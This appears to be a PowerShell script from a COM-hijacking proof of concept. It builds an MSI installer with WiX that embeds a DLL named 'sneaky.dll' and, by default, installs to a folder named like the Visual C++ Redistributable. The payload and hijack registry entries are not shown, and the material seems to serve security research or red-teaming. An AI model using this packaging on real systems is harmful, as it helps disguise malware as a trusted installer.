param(
    [ValidateSet("auto","x64","x86")]
    [string]$Arch = "auto",
    [string]$InstallDir = '[%LOCALAPPDATA]\VcRedist'
)

$ErrorActionPreference = "Stop"

# Resolve auto arch
if ($Arch -eq "auto") { $Arch = "x64" }
$baseDir = Split-Path -Parent (Split-Path -Parent (Split-Path -Parent $PSScriptRoot))
$pocDir = $PSScriptRoot

Write-Host "`n[+] Arch       : $Arch" -ForegroundColor Cyan
Write-Host "[+] InstallDir : $InstallDir" -ForegroundColor Cyan

$candle = Join-Path $baseDir "tools\wix\candle.exe"
$light  = Join-Path $baseDir "tools\wix\light.exe"

$buildDir = Join-Path $pocDir "build"
if (-not (Test-Path $buildDir)) { New-Item -ItemType Directory -Path $buildDir | Out-Null }

$wxsSrc   = Join-Path $pocDir "src\poc-6-com-hijack.wxs"
$wxsBuild = Join-Path $buildDir "poc-6-com-hijack.wxs"
$msiOut   = Join-Path $buildDir "poc-6-com-hijack.msi"
$dllSrc   = Join-Path $pocDir "bin\sneaky.dll"
$dllBuild = Join-Path $buildDir "sneaky.dll"

# Step 1: Copy DLL next to WXS for cabinet embedding
Write-Host "`n[+] Step 1: Copying sneaky.dll for embedding..." -ForegroundColor Green
Copy-Item $dllSrc $dllBuild -Force

# Step 2: Prepare WXS with fresh GUIDs
Write-Host "`n[+] Step 2: Preparing WXS with fresh GUIDs..." -ForegroundColor Green
$guid = [guid]::NewGuid().ToString().ToUpper()
$componentGuid = [guid]::NewGuid().ToString().ToUpper()
$wxsContent = Get-Content $wxsSrc -Raw
$wxsContent = $wxsContent -replace "AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE", $guid
$wxsContent = $wxsContent -replace "CHANGEME_4", $componentGuid
$wxsContent = $wxsContent.Replace('[%LOCALAPPDATA]\VcRedist', $InstallDir)
Set-Content -Path $wxsBuild -Value $wxsContent -Encoding UTF8

# Step 3: Compile
Write-Host "`n[+] Step 3: Compiling .wxs into .wixobj..." -ForegroundColor Green
& $candle $wxsBuild -arch $Arch -out "$buildDir\"
$wixobj = $wxsBuild -replace "\.wxs$", ".wixobj"

# Step 4: Link
Write-Host "`n[+] Step 4: Linking .wixobj into .msi..." -ForegroundColor Green
& $light -ext WixUIExtension -cultures:en-us -dcl:high -out $msiOut $wixobj

# Cleanup temp files
Remove-Item $dllBuild -Force -ErrorAction SilentlyContinue
Remove-Item "$buildDir\*.wixpdb" -Force -ErrorAction SilentlyContinue
Remove-Item "$buildDir\*.wixobj" -Force -ErrorAction SilentlyContinue

Write-Host "`n[+] Done: $msiOut" -ForegroundColor Green
